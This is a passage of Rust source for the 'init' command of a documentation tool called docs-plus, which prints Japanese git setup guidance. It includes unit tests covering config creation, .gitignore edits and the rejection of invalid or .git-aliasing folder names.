                l.push(format!("{STEP}{rest}"));
            }
            step(
                l,
                0,
                format!(
                    "直さないと、status や search などがこのエラーで止まります。docs-plus sync も同じエラーで止まるので、先に設定ファイルを直すか、消してから docs-plus init をやり直してください。ほかの前提は、公開ブランチ {shown} で確かめました"
                ),
            );
        }
    }
}

/// 「前提の確認」の節の行。上から順に実行すれば済む並び（コミット → 公開ブランチ → origin → 設定ファイル）にする。
/// ただし設定を読めないときは、設定ファイルを先頭に出す（公開ブランチの手順の `docs-plus sync` も同じエラーで止まるため）。
fn prereq_lines(p: &Prereqs) -> Vec<String> {
    // `b` を使うコマンドの行は、`p.branch_valid` のときだけ作る。そうでない値は、表示のために見える形にする
    let shown = if p.branch_valid {
        p.public_branch.clone()
    } else {
        format!("「{}」", config::escape_hidden(&p.public_branch))
    };
    let b = &shown;
    let mut l = vec!["前提の確認:".to_string()];
    l.push(format!(
        "  確かめる公開ブランチ: {b}（{}）",
        branch_from_label(p)
    ));
    if p.config_error.is_some() {
        config_lines(p, b, &mut l);
    }

    // コミット
    let no_commits = p.commits == Commits::No;
    match &p.commits {
        Commits::Yes => l.push("  [済] コミットがあります".to_string()),
        Commits::Unknown(why) => {
            let mut it = why.lines();
            l.push(format!(
                "  [?] コミットの有無を確かめられませんでした: {}",
                it.next().unwrap_or("")
            ));
            for rest in it {
                l.push(format!("{STEP}{rest}"));
            }
        }
        Commits::No => {
            l.push("  [未] コミットがありません（空のリポジトリ）".to_string());
            step(
                &mut l,
                0,
                "初期コミットを作る手順（README.md なども一緒にコミットしてかまいません）:".into(),
            );
            if p.add_files.is_empty() {
                step(
                    &mut l,
                    1,
                    "git commit --allow-empty -m \"docs+ を導入する\"".into(),
                );
            } else {
                // :/ はリポジトリのルートからのパス（サブフォルダで打っても通る）
                let files: Vec<String> = p.add_files.iter().map(|f| format!(":/{f}")).collect();
                step(&mut l, 1, format!("git add {}", files.join(" ")));
                step(&mut l, 1, "git commit -m \"docs+ を導入する\"".into());
            }
            if p.branch_valid && p.current_branch.as_deref() != Some(b.as_str()) {
                step(&mut l, 1, format!("git branch -M {b}"));
            }
            if p.branch_valid && p.has_origin {
                step(&mut l, 1, format!("git push -u {REMOTE} {b}"));
            }
            // init は fetch しないので、GitHub 側にだけコミットがある（README を足して作ったなど）ことは分からない。
            // そのまま初期コミットを push すると断られるので、先に fetch して確かめ直す道を示す
            let add_origin = if p.has_origin {
                String::new()
            } else {
                format!("git remote add {REMOTE} <GitHub のリポジトリの URL> と ")
            };
            step(
                &mut l,
                0,
                format!(
                    "GitHub のリポジトリにすでにコミットがあるとき（README を足して作ったなど）は、この手順の代わりに {add_origin}git fetch {REMOTE} のあとで、もう一度 docs-plus init を実行してください"
                ),
            );
            if let Some(text) = move_aside_note(p, "docs-plus sync", "sync") {
                step(&mut l, 0, text);
            }
            // ローカルで初期コミットを作ってから push を断られることが多い。ただの git pull は
            // 関係のない履歴として止まるので、--rebase でローカルのコミットを載せ直す
            if p.branch_valid {
                step(
                    &mut l,
                    0,
                    format!(
                        "初期コミットは「変更は PR を通す」の例外です。ブランチ保護などで直接 push できないときは、GitHub の画面で README を作って最初のコミットにし、git pull --rebase {REMOTE} {b} で取り込んでください（ローカルで作ったコミットは、その上に載せ直されます。それは PR で入れます）"
                    ),
                );
            }
        }
    }

    // 公開ブランチ
    if !p.branch_valid {
        l.push(format!("  [未] 公開ブランチの名前として使えません: {b}"));
        step(
            &mut l,
            0,
            format!(
                "{} の public_branch に、ブランチ名として使える値（文字・数字と . _ / - だけ。日本語などの文字も使えます）を書いてください。直すまで、この値を使うコマンドは案内しません",
                branch_file(p)
            ),
        );
    } else if no_commits {
        l.push(format!(
            "  [未] 公開ブランチ {b} はまだありません（初期コミットで作られます）"
        ));
    } else if matches!(p.commits, Commits::Unknown(_)) {
        l.push(format!(
            "  [?] 公開ブランチ {b} の有無を確かめられませんでした（コミットの有無を確かめられなかったため）"
        ));
    } else if let Some(old) = p.stale_origin_head.as_ref().filter(|_| !p.origin_public) {
        // origin の既定のブランチは別の名前に変わっているかもしれず、既定の名前を push すると
        // 不要なブランチができる。origin/HEAD を直して、今の既定のブランチを使ってもらう
        let found = if old == b {
            format!("既定の公開ブランチも同じ {b} なので、使えるブランチがありません")
        } else {
            format!("公開ブランチを既定の {b} にしましたが、{REMOTE}/{b} もありません")
        };
        l.push(format!(
            "  [未] {REMOTE}/HEAD が、もう無い {REMOTE}/{old} を指したままです。{found}（GitHub で既定のブランチの名前を変えたあとの古い clone など。最後に fetch した時点の記録です）"
        ));
        step(
            &mut l,
            0,
            format!("{REMOTE}/HEAD を今の既定のブランチに直す手順:"),
        );
        step(&mut l, 1, format!("git fetch {REMOTE}"));
        step(&mut l, 1, format!("git remote set-head {REMOTE} -a"));
        step(
            &mut l,
            0,
            format!(
                "そのあと、もう一度 docs-plus init を実行してください。別のブランチを公開ブランチにするときは、{} の public_branch に書いてください",
                branch_file(p)
            ),
        );
    } else if p.local_public && p.origin_public {
        l.push(format!(
            "  [済] 公開ブランチ {b} があります（ローカルと {REMOTE}/{b}）"
        ));
    } else if p.local_public {
        if p.has_origin {
            l.push(format!(
                "  [未] 公開ブランチ {b} はローカルにありますが、{REMOTE}/{b} がありません（最後に fetch した時点の記録です。init は fetch しません）"
            ));
            step(&mut l, 0, format!("{REMOTE} に送る手順:"));
            step(&mut l, 1, format!("git push -u {REMOTE} {b}"));
            step(
                &mut l,
                0,
                format!(
                    "すでに {REMOTE} にあるときは、git fetch {REMOTE} のあとでもう一度 docs-plus init を実行してください"
                ),
            );
        } else {
            // origin の手順（下）で push する
            l.push(format!(
                "  [済] 公開ブランチ {b} があります（ローカル。{REMOTE} への push は下の手順）"
            ));
        }
    } else if p.origin_public {
        l.push(format!(
            "  [未] 公開ブランチ {b} がローカルにありません（{REMOTE}/{b} はあります）"
        ));
        // HEAD にコミットが無いと、sync は origin のブランチを作業ツリーに取り出す
        if !p.head_commit
            && let Some(text) = move_aside_note(p, "docs-plus sync", "sync")
        {
            step(&mut l, 0, text);
        }
        step(&mut l, 0, "ローカルに作る手順:".into());
        step(&mut l, 1, "docs-plus sync".into());
    } else {
        l.push(format!("  [未] 公開ブランチ {b} がありません"));
        if p.head_commit {
            step(&mut l, 0, "作る手順（今のブランチから作る場合）:".into());
            step(&mut l, 1, format!("git branch {b}"));
            if p.has_origin {
                step(&mut l, 1, format!("git push -u {REMOTE} {b}"));
            }
        } else if !p.origin_branches.is_empty() {
            // fetch しただけで、今のブランチ（HEAD）がまだコミットを指さない。git branch は使えない。
            // origin_branches は名前順で、origin の既定のブランチとは限らない。選べるのは、1 つしか無いときと
            // origin/HEAD があるときだけ。それ以外は、どれから作るかを利用者に決めてもらう
            let chosen = match (p.origin_branches.as_slice(), &p.origin_head) {
                ([only], _) => Some((only, format!("{REMOTE} にあるブランチ（{only}）"))),
                (_, Some(head)) => Some((head, format!("{REMOTE} の既定のブランチ（{head}）"))),
                _ => None,
            };
            let head_no_commit =
                format!("今のブランチにはまだコミットが無いので、git branch {b} は使えません。");
            let aside = move_aside_note(p, "git switch -c", "git switch -c");
            if let Some((from, what)) = chosen {
                step(&mut l, 0, format!("{head_no_commit}{what}から作ります"));
                if let Some(text) = aside {
                    step(&mut l, 0, text);
                }
                step(
                    &mut l,
                    0,
                    "作る手順（origin のブランチから作る場合）:".into(),
                );
                step(&mut l, 1, format!("git switch -c {b} {REMOTE}/{from}"));
            } else {
                step(
                    &mut l,
                    0,
                    format!(
                        "{head_no_commit}{REMOTE} にあるブランチ（{}）のどれから作るかは、{REMOTE}/HEAD が無く決められないので、選んでください。一覧は git branch -r で見られます",
                        list_branches(&p.origin_branches)
                    ),
                );
                if let Some(text) = aside {
                    step(&mut l, 0, text);
                }
                step(
                    &mut l,
                    0,
                    "作る手順（<ブランチ名> は選んだブランチの名前に置き換えてください）:".into(),
                );
                step(
                    &mut l,
                    1,
                    format!("git switch -c {b} {REMOTE}/<ブランチ名>"),
                );
            }
            if p.has_origin {
                step(&mut l, 1, format!("git push -u {REMOTE} {b}"));
            }
        } else {
            step(
                &mut l,
                0,
                format!(
                    "今のブランチにはまだコミットが無いので、git branch {b} は使えません。{REMOTE} のブランチも見つかりません。git fetch {REMOTE} のあとで、もう一度 docs-plus init を実行してください"
                ),
            );
        }
        step(
            &mut l,
            0,
            format!(
                "{REMOTE} にあるブランチなど、別のブランチを公開ブランチにするときは、{} の public_branch を書き換えてください",
                branch_file(p)
            ),
        );
    }
    // origin/HEAD が古くても、origin に既定の名前のブランチがあれば公開ブランチとしてそのまま使える。
    // 前提は満たしているので [未] にはせず、origin/HEAD の直し方を補足するだけにする
    if let Some(old) = p.stale_origin_head.as_ref().filter(|_| p.origin_public) {
        step(
            &mut l,
            0,
            format!(
                "補足: {REMOTE}/HEAD が、もう無い {REMOTE}/{old} を指したままなので、公開ブランチは {REMOTE} にある既定の {b} にしました（最後に fetch した時点の記録です）。{REMOTE}/HEAD を今の既定のブランチに直すには:"
            ),
        );
        step(&mut l, 1, format!("git fetch {REMOTE}"));
        step(&mut l, 1, format!("git remote set-head {REMOTE} -a"));
    }

    // origin
    if p.has_origin {
        l.push(format!("  [済] {REMOTE} があります"));
    } else {
        l.push(format!(
            "  [未] {REMOTE} がありません（docs+ は remote に {REMOTE} を使います）"
        ));
        step(&mut l, 0, "追加する手順:".into());
        step(
            &mut l,
            1,
            format!("git remote add {REMOTE} <GitHub のリポジトリの URL>"),
        );
        if p.branch_valid {
            step(&mut l, 1, format!("git push -u {REMOTE} {b}"));
        }
    }

    if p.config_error.is_none() {
        config_lines(p, b, &mut l);
    }

    l.push(String::new());
    l.push(if p.ok() {
        "  前提は済んでいます（自分で確かめることは下にあります）".to_string()
    } else {
        "  足りない前提があります。上の手順のあとで docs-plus init をもう一度実行すると、確かめ直せます".to_string()
    });
    l.push(String::new());
    l.push("  自分で確かめること:".to_string());
    l.push("    - git の認証が済んでいて、origin に push できること（docs+ は資格情報を持たず、git の設定をそのまま使います）".to_string());
    l.push("    - レビュー担当者（リーダー）が決まっていること".to_string());
    l.push(String::new());
    l.push("  ブランチ保護について:".to_string());
    l.push(format!("    - 検索の行動の記録は、.docs-plus/analytics/ の変更を公開ブランチ {b} に直接 push します（「変更は PR を通す」の例外）"));
    l.push(format!("    - ブランチ保護で {b} への push を PR 必須にしているときは、.docs-plus/analytics/ への push を許す設定が要ります。記録を止める人は {LOCAL_CONFIG_FILE} に [user] analytics = false と書きます"));
    l
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::git::testutil::{TestRepo, git};

    fn ov(p: &Path) -> Overrides {
        Overrides {
            repo: Some(p.to_path_buf()),
            ..Default::default()
        }
    }

    fn created(r: &InitReport) -> &Detected {
        match &r.config {
            ConfigOutcome::Created(d) => d,
            other => panic!("created ではありません: {other:?}"),
        }
    }

    #[test]
    fn creates_config_with_detected_values() {
        let repo = TestRepo::new();
        repo.commit_files(&[("documents/a.md", "# a\n")], "docs");
        let r = run(&ov(&repo.clone)).unwrap();
        assert_eq!(
            r.config,
            ConfigOutcome::Created(Detected {
                docs_dir: "documents".into(),
                docs_dir_from: DocsDirFrom::Found,
                public_branch: "main".into(),
                branch_from: BranchFrom::OriginHead,
            })
        );
        let cfg = Config::load(&ov(&repo.clone)).unwrap();
        assert_eq!(cfg.docs_dir, "documents");
        assert_eq!(cfg.docs_dir_source, "config");
        assert_eq!(cfg.public_branch, "main");
        assert_eq!(cfg.config_files.len(), 1);
    }

    #[test]
    fn keeps_existing_config() {
        let repo = TestRepo::new();
        let p = repo.clone.join(CONFIG_FILE);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(&p, "これは壊れた = [設定\n").unwrap();
        let r = run(&ov(&repo.clone)).unwrap();
        assert_eq!(r.config, ConfigOutcome::AlreadyExists);
        assert_eq!(
            std::fs::read_to_string(&p).unwrap(),
            "これは壊れた = [設定\n"
        );
    }

    #[test]
    fn default_docs_dir_when_not_found() {
        let repo = TestRepo::new();
        let r = run(&ov(&repo.clone)).unwrap();
        let d = created(&r);
        assert_eq!(d.docs_dir, "documents");
        assert_eq!(d.docs_dir_from, DocsDirFrom::Default);
    }

    #[test]
    fn creates_config_without_commits() {
        let tmp = tempfile::tempdir().unwrap();
        git(tmp.path(), &["init", "-q", "-b", "main"]);
        std::fs::create_dir_all(tmp.path().join("Documents")).unwrap();
        std::fs::write(tmp.path().join("Documents/a.md"), "# a\n").unwrap();
        let r = run(&ov(tmp.path())).unwrap();
        assert_eq!(
            *created(&r),
            Detected {
                docs_dir: "Documents".into(),
                docs_dir_from: DocsDirFrom::Found,
                public_branch: "main".into(),
                branch_from: BranchFrom::Default,
            }
        );
        // origin/HEAD が無いときは public_branch を書かない（あとで origin/HEAD ができたら従う）
        let text = std::fs::read_to_string(tmp.path().join(CONFIG_FILE)).unwrap();
        let t: toml::Table = text.parse().unwrap();
        assert!(t["docs"].as_table().unwrap().get("public_branch").is_none());
        assert!(
            render(&r).contains(
                "公開ブランチ: main（origin/HEAD が無いので既定。設定には書かず、自動で決めます）"
            ),
            "{}",
            render(&r)
        );
    }

    #[test]
    fn default_public_branch_follows_origin_head_later() {
        // git init → remote add → push で作ったリポジトリ（origin/HEAD なし）
        let repo = TestRepo::new();
        git(&repo.clone, &["remote", "set-head", "origin", "-d"]);
        let r = run(&ov(&repo.clone)).unwrap();
        assert_eq!(created(&r).branch_from, BranchFrom::Default);
        let load = || Config::load(&ov(&repo.clone)).unwrap().public_branch;
        assert_eq!(load(), "main");
        // あとで origin/HEAD ができたら、設定ファイルの値ではなくそれに従う
        git(&repo.clone, &["push", "-q", "origin", "HEAD:trunk"]);
        git(&repo.clone, &["remote", "set-head", "origin", "trunk"]);
        assert_eq!(load(), "trunk");
    }

    #[test]
    fn uses_docs_dir_option_and_rejects_bad_one() {
        let repo = TestRepo::new();
        let o = Overrides {
            repo: Some(repo.clone.clone()),
            docs_dir: Some("knowledge".into()),
        };
        let r = run(&o).unwrap();
        assert_eq!(created(&r).docs_dir, "knowledge");
        assert_eq!(created(&r).docs_dir_from, DocsDirFrom::Arg);
        let text = std::fs::read_to_string(repo.clone.join(CONFIG_FILE)).unwrap();
        let t: toml::Table = text.parse().unwrap();
        assert_eq!(t["docs"]["dirs"][0].as_str(), Some("knowledge"));

        let bad = TestRepo::new();
        let o = Overrides {
            repo: Some(bad.clone.clone()),
            docs_dir: Some("../x".into()),
        };
        assert!(run(&o).is_err());
        assert!(!bad.clone.join(".docs-plus").exists());
        assert!(!bad.clone.join(".gitignore").exists());
    }

    /// `--docs-dir` が Windows で使えない名前なら、設定ファイルを作る前に断る
    #[test]
    fn rejects_windows_invalid_docs_dir_option() {
        for (dir, why) in [
            ("con", "Windows の予約名"),
            ("docs/aux", "Windows の予約名"),
            ("conin$", "Windows の予約名"),
            ("a:b", "Windows で使えない文字"),
            ("docs.", "`.` か空白で終わる"),
        ] {
            let bad = TestRepo::new();
            let e = run(&Overrides {
                repo: Some(bad.clone.clone()),
                docs_dir: Some(dir.into()),
            })
            .unwrap_err();
            assert_eq!(e.code, crate::error::Code::InvalidArgument, "{dir}: {e}");
            assert!(e.message.contains(why), "{dir}: {e}");
            assert!(!bad.clone.join(".docs-plus").exists(), "{dir}");
            assert!(!bad.clone.join(".gitignore").exists(), "{dir}");
        }
    }

    /// `--docs-dir` が git の拒む名前か先頭が `.docs-plus` なら、設定ファイルを作る前に断る
    #[test]
    fn rejects_docs_dir_option_git_rejects_or_docs_plus_dir() {
        for (dir, why) in [
            ("a//b", "空のフォルダ名"),
            (".git", "`.git` の別名"),
            (".GIT.", "`.git` の別名"),
            (".docs-plus", "`.docs-plus`"),
            ("git~1", "`.git` の別名"),
            ("\u{200c}git~1", "`.git` の別名"),
            ("git\u{200c}~1", "`.git` の別名"),
            ("docs/GIT~1\u{feff}", "`.git` の別名"),
        ] {
            let bad = TestRepo::new();
            let e = run(&Overrides {
                repo: Some(bad.clone.clone()),
                docs_dir: Some(dir.into()),
            })
            .unwrap_err();
            assert_eq!(e.code, crate::error::Code::InvalidArgument, "{dir}: {e}");
            assert!(e.message.contains(why), "{dir}: {e}");
            assert!(!bad.clone.join(".docs-plus").exists(), "{dir}");
            assert!(!bad.clone.join(".gitignore").exists(), "{dir}");
        }
    }

    #[test]
    fn writes_to_repo_root_from_subfolder() {
        let repo = TestRepo::new();
        let sub = repo.clone.join("sub");
        std::fs::create_dir_all(&sub).unwrap();
        run(&ov(&sub)).unwrap();
        assert!(repo.clone.join(CONFIG_FILE).exists());
        assert!(!sub.join(".docs-plus").exists());
    }

    #[test]
    fn auto_public_branch_matches_config_load() {
        let repo = TestRepo::new();
        let g = Git::discover(&repo.clone).unwrap();
        let loaded = || Config::load(&ov(&repo.clone)).unwrap().public_branch;
        assert_eq!(
            detect_public_branch(&g),
            ("main".into(), BranchFrom::OriginHead)
        );
        assert_eq!(loaded(), "main");

        git(&repo.clone, &["push", "-q", "origin", "HEAD:trunk"]);
        git(&repo.clone, &["remote", "set-head", "origin", "trunk"]);
        assert_eq!(
            detect_public_branch(&g),
            ("trunk".into(), BranchFrom::OriginHead)
        );
        assert_eq!(loaded(), "trunk");

        git(&repo.clone, &["remote", "set-head", "origin", "-d"]);
        assert_eq!(
            detect_public_branch(&g),
            ("main".into(), BranchFrom::Default)
        );
        assert_eq!(loaded(), "main");
    }

    #[test]
    fn config_toml_full_text() {
        let pinned = Detected {
            docs_dir: "documents".into(),
            docs_dir_from: DocsDirFrom::Found,
            public_branch: "trunk".into(),
            branch_from: BranchFrom::OriginHead,
        };
        assert_eq!(
            config_toml(&pinned),
            "# docs+ の設定（チームで共通。コミットする）。docs-plus init が作りました\n\
             # 人ごとの設定（利用者名など）は .docs-plus/config.local.toml に書きます（コミットしない）\n\
             \n\
             [docs]\n\
             # 文書フォルダ（リポジトリのルートからの相対パス）\n\
             dirs = [\"documents\"]\n\
             # 公開ブランチ（正本として読むブランチ）\n\
             public_branch = \"trunk\"\n"
        );
        let auto = Detected {
            docs_dir: "documents".into(),
            docs_dir_from: DocsDirFrom::Default,
            public_branch: "main".into(),
            branch_from: BranchFrom::Default,
        };
        assert_eq!(
            config_toml(&auto),
            "# docs+ の設定（チームで共通。コミットする）。docs-plus init が作りました\n\
             # 人ごとの設定（利用者名など）は .docs-plus/config.local.toml に書きます（コミットしない）\n\
             \n\
             [docs]\n\
             # 文書フォルダ（リポジトリのルートからの相対パス）\n\
             # 書かなければ自動で探します（documents/ か Documents/）。決めたいときは外して書きます\n\
             # dirs = [\"documents\"]\n\
             # 公開ブランチ（正本として読むブランチ）\n\
             # 書かなければ origin/HEAD が指すブランチ（無ければ main）。決めたいときは外して書きます\n\
             # public_branch = \"main\"\n"
        );
        let t: toml::Table = config_toml(&auto).parse().unwrap();
        assert!(t["docs"].as_table().unwrap().is_empty());
    }

    #[test]
    fn create_new_file_removes_partial_file_on_error() {
        use std::io::Write;
        let tmp = tempfile::tempdir().unwrap();
        let p = tmp.path().join("config.toml");
        let e = create_new_file(&p, |f| {
            f.write_all(b"[docs]\n")?;
            Err(std::io::Error::other("ディスクがいっぱい"))
        })
        .unwrap_err();
        assert_eq!(e.to_string(), "ディスクがいっぱい");
        assert!(!p.exists());
        // 消したので、次は作れる
        assert!(create_new_file(&p, |f| f.write_all(b"a")).unwrap());
        assert_eq!(std::fs::read_to_string(&p).unwrap(), "a");
        // すでにあれば触らない
        assert!(!create_new_file(&p, |f| f.write_all(b"b")).unwrap());
        assert_eq!(std::fs::read_to_string(&p).unwrap(), "a");
    }

    #[test]
    fn write_failed_reports_leftover_file() {
        let p = Path::new("x/config.toml");
        let e = || std::io::Error::other("ディスクがいっぱい");
        assert_eq!(
            write_failed(p, e(), Ok(())).to_string(),
            "ディスクがいっぱい"
        );
        let msg = write_failed(p, e(), Err(std::io::Error::other("使用中"))).to_string();
        assert!(msg.starts_with("ディスクがいっぱい。"), "{msg}");
        assert!(
            msg.contains(&format!(
                "作りかけの {} が残っています。消してからやり直してください",
                p.display()
            )),
            "{msg}"
        );
        assert!(msg.contains("使用中"), "{msg}");
    }

    #[test]
    fn existing_config_branch_ignores_local_config() {
        let repo = TestRepo::new();
        run(&ov(&repo.clone)).unwrap();
        // 人ごとの public_branch は、チームで共有する監査の例に入れない
        std::fs::write(
            repo.clone.join(LOCAL_CONFIG_FILE),
            "[docs]\npublic_branch = \"mine\"\n",
        )
        .unwrap();
        let r = run(&ov(&repo.clone)).unwrap();
        assert_eq!(r.config, ConfigOutcome::AlreadyExists);
        assert_eq!(r.public_branch, "main");
        assert_eq!(r.prereqs.config_error, None);
        // config.toml の値は使う
        std::fs::write(
            repo.clone.join(CONFIG_FILE),
            "[docs]\npublic_branch = \" trunk \"\n",
        )
        .unwrap();
        assert_eq!(run(&ov(&repo.clone)).unwrap().public_branch, "trunk");
    }

    #[test]
    fn warns_about_broken_local_config_even_when_created() {
        let repo = TestRepo::new();
        let p = repo.clone.join(LOCAL_CONFIG_FILE);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(&p, "[docs\n").unwrap();
        let r = run(&ov(&repo.clone)).unwrap();
        assert!(matches!(r.config, ConfigOutcome::Created(_)));
        let w = r.prereqs.config_error.as_deref().unwrap();
        assert!(w.contains("config.local.toml"), "{w}");
        // 設定は 1 回だけ読むので、エラーの文は出力に 1 回だけ。「注意:」は出ない
        let out = render(&r);
        assert_eq!(out.matches("TOML parse error").count(), 1, "{out}");
        assert!(!out.contains("注意: "), "{out}");
        assert!(out.contains("[未] 設定の読み込みに失敗しました"), "{out}");
    }

    #[test]
    fn warns_about_invalid_dirs_but_not_hidden_by_docs_dir_arg() {
        let repo = TestRepo::new();
        let p = repo.clone.join(CONFIG_FILE);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(&p, "[docs]\ndirs = [\"../x\"]\npublic_branch = \"trunk\"\n").unwrap();
        let o = Overrides {
            repo: Some(repo.clone.clone()),
            docs_dir: Some("documents".into()),
        };
        let r = run(&o).unwrap();
        let with_arg = r.prereqs.config_error.clone();
        assert!(with_arg.is_some());
        // --docs-dir の有無で、設定の dirs の誤りの知らせ方は変わらない
        let r2 = run(&ov(&repo.clone)).unwrap();
        assert_eq!(r2.prereqs.config_error, with_arg);
        // 公開ブランチは config.toml から取る（警告とは別）
        assert_eq!(r.public_branch, "trunk");
    }

    #[test]
    fn warns_about_broken_existing_config() {
        let repo = TestRepo::new();
        let p = repo.clone.join(CONFIG_FILE);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(&p, "[docs]\npublic_branh = \"trunk\"\n").unwrap();
        let r = run(&ov(&repo.clone)).unwrap();
        assert_eq!(r.public_branch, "main");
        let w = r.prereqs.config_error.as_deref().unwrap();
        assert!(w.contains("config.toml を読めません"), "{w}");
        assert!(w.contains("public_branh"), "{w}");
        // 同じエラーは前提の確認（設定ファイル）で出すので、設定ファイルの節では重ねない
        let out = render(&r);
        assert_eq!(out.matches("TOML parse error").count(), 1, "{out}");
        assert!(!out.contains("注意: "), "{out}");
        assert!(out.contains("[未] 設定の読み込みに失敗しました"), "{out}");
    }

    #[test]
    fn ignore_warning_lines_are_indented() {
        let mut r = sample_report(
            ConfigOutcome::AlreadyExists,
            GitignoreOutcome::AlreadyPresent,
        );
        r.ignore_warnings = vec!["x を読めません: 1行目\n2行目\n直してください".into()];
        let out = render(&r);
        assert!(
            out.contains("  注意: x を読めません: 1行目\n    2行目\n    直してください\n"),
            "{out}"
        );
    }

    #[test]
    fn audit_workflow_uses_public_branch() {
        let yaml =
            |b: &str| -> serde_json::Value { serde_saphyr::from_str(&audit_workflow(b)).unwrap() };
        for b in ["main", "trunk", "release/v1", "1.0", "true", "it's", "a b"] {
            assert_eq!(
                yaml(b)["on"]["push"]["branches"],
                serde_json::json!([b]),
                "{b}"
            );
        }
        assert!(
            audit_workflow("trunk")
                .lines()
                .any(|l| l == "    branches: [trunk]")
        );
        assert!(
            audit_workflow("1.0")
                .lines()
                .any(|l| l == "    branches: ['1.0']")
        );
        assert!(
            audit_workflow("it's")
                .lines()
                .any(|l| l == "    branches: ['it''s']")
        );
    }

    #[test]
    fn config_toml_quotes_values() {
        let d = Detected {
            docs_dir: "a\"b".into(),
            docs_dir_from: DocsDirFrom::Arg,
            public_branch: "x\\y".into(),
            branch_from: BranchFrom::OriginHead,
        };
        let t: toml::Table = config_toml(&d).parse().unwrap();
        assert_eq!(t["docs"]["dirs"][0].as_str(), Some("a\"b"));
        assert_eq!(t["docs"]["public_branch"].as_str(), Some("x\\y"));
    }

    #[test]
    fn gitignore_addition_cases() {
        let l = LOCAL_CONFIG_FILE;
        assert_eq!(gitignore_addition(None), Some(format!("{l}\n")));
        assert_eq!(gitignore_addition(Some("")), Some(format!("{l}\n")));
        assert_eq!(
            gitignore_addition(Some("target/\n")),
            Some(format!("{l}\n"))
        );
        assert_eq!(
            gitignore_addition(Some("target/")),
            Some(format!("\n{l}\n"))
        );
        assert_eq!(
            gitignore_addition(Some("target/\r\n")),
            Some(format!("{l}\r\n"))
        );
        assert_eq!(
            gitignore_addition(Some("a\r\nb")),
            Some(format!("\r\n{l}\r\n"))
        );
        assert_eq!(gitignore_addition(Some(&format!("a\n{l}\n"))), None);
        assert_eq!(gitignore_addition(Some(&format!("/{l}\n"))), None);
        assert_eq!(gitignore_addition(Some(&format!("a\r\n{l}  \r\n"))), None);
        // 行頭の空白は git が取り除かない（ルールとして効かない）ので、無いものとして足す
        assert_eq!(
            gitignore_addition(Some(&format!("a\r\n  {l}  \r\n"))),
            Some(format!("{l}\r\n"))
        );
        assert_eq!(
            gitignore_addition(Some(&format!("\t{l}\n"))),
            Some(format!("{l}\n"))
        );
        assert_eq!(gitignore_addition(Some(&format!("{l}\r"))), None);
        assert_eq!(
            gitignore_addition(Some(&format!("# {l}\n"))),
            Some(format!("{l}\n"))
        );
    }

    #[test]
    fn ensure_gitignore_creates_appends_and_skips() {
        let l = LOCAL_CONFIG_FILE;
        let tmp = tempfile::tempdir().unwrap();
        let p = tmp.path().join(GITIGNORE_FILE);
        assert_eq!(
            ensure_gitignore(tmp.path()).unwrap(),
            GitignoreOutcome::Created
        );
        assert_eq!(std::fs::read_to_string(&p).unwrap(), format!("{l}\n"));

        std::fs::write(&p, "target/\n").unwrap();
        assert_eq!(
            ensure_gitignore(tmp.path()).unwrap(),
            GitignoreOutcome::Appended
        );
        assert_eq!(
            std::fs::read_to_string(&p).unwrap(),
            format!("target/\n{l}\n")
        );

        assert_eq!(
            ensure_gitignore(tmp.path()).unwrap(),
            GitignoreOutcome::AlreadyPresent
        );
        let text = std::fs::read_to_string(&p).unwrap();
        assert_eq!(text.lines().filter(|x| *x == l).count(), 1);
    }

    fn sample_report(config: ConfigOutcome, gitignore: GitignoreOutcome) -> InitReport {
        InitReport {
            root: PathBuf::from("/tmp/work"),
            config,
            gitignore,
            docs_dir_arg_unused: false,
            ignore_warnings: Vec::new(),
            public_branch: "main".into(),
            prereqs: ok_prereqs(),
        }
    }

    /// 前提がすべて済んだ値。
    fn ok_prereqs() -> Prereqs {
        Prereqs {
            public_branch: "main".into(),
            branch_from: PublicBranchFrom::OriginHead,
            branch_valid: true,
            stale_origin_head: None,
            commits: Commits::Yes,
            local_public: true,
            origin_public: true,
            has_origin: true,
            config_error: None,
            head_commit: true,
            origin_branches: vec!["main".into()],
            origin_head: None,
            own_gitignore: false,
            current_branch: Some("main".into()),
            add_files: vec![".gitignore".into(), ".docs-plus/config.toml".into()],
        }
    }

    #[test]
    fn render_shows_created_files_and_values() {
        let d = Detected {
            docs_dir: "documents".into(),
            docs_dir_from: DocsDirFrom::Found,
            public_branch: "main".into(),
            branch_from: BranchFrom::OriginHead,
        };
        let out = render(&sample_report(
            ConfigOutcome::Created(d),
            GitignoreOutcome::Appended,
        ));
        // 前提の確認の節は prereq_lines のテストで見る。ここではその見出しまでを全文で比べる
        let head = &out[..out.find("前提の確認:\n").unwrap() + "前提の確認:\n".len()];
        assert_eq!(
            head,
            "docs+ init: /tmp/work\n\
             \n\
             設定ファイル:\n  \
             作りました: .docs-plus/config.toml\n    \
             文書フォルダ: documents/（自動で見つけました）\n    \
             公開ブランチ: main（origin/HEAD が指すブランチ）\n  \
             足しました: .gitignore に .docs-plus/config.local.toml\n  \
             コミットしてください: .docs-plus/config.toml、.gitignore（.docs-plus/config.toml はチームで共通の設定です）\n\
             \n\
             前提の確認:\n"
        );
    }

    #[test]
    fn render_shows_existing_files() {
        let out = render(&sample_report(
            ConfigOutcome::AlreadyExists,
            GitignoreOutcome::AlreadyPresent,
        ));
        // 前提の確認の節は prereq_lines のテストで見る。ここではその見出しまでを全文で比べる
        let head = &out[..out.find("前提の確認:\n").unwrap() + "前提の確認:\n".len()];
        assert_eq!(
            head,
            "docs+ init: /tmp/work\n\
             \n\
             設定ファイル:\n  \
             作りませんでした: .docs-plus/config.toml はすでにあります（上書きしません）\n  \
             足しませんでした: .gitignore にはすでに .docs-plus/config.local.toml があります\n\
             \n\
             前提の確認:\n"
        );
    }

    #[test]
    fn default_docs_dir_is_not_pinned_in_config() {
        let repo = TestRepo::new();
        let r = run(&ov(&repo.clone)).unwrap();
        assert_eq!(created(&r).docs_dir_from, DocsDirFrom::Default);
        let text = std::fs::read_to_string(repo.clone.join(CONFIG_FILE)).unwrap();
        assert_eq!(text, config_toml(created(&r)));
        let lines: Vec<&str> = text.lines().collect();
        assert_eq!(lines.len(), 9, "{text}");
        assert_eq!(lines[6], "# dirs = [\"documents\"]", "{text}");
        assert_eq!(lines[8], "public_branch = \"main\"", "{text}");
        assert!(text.ends_with("\"main\"\n"), "{text}");
        let t: toml::Table = text.parse().unwrap();
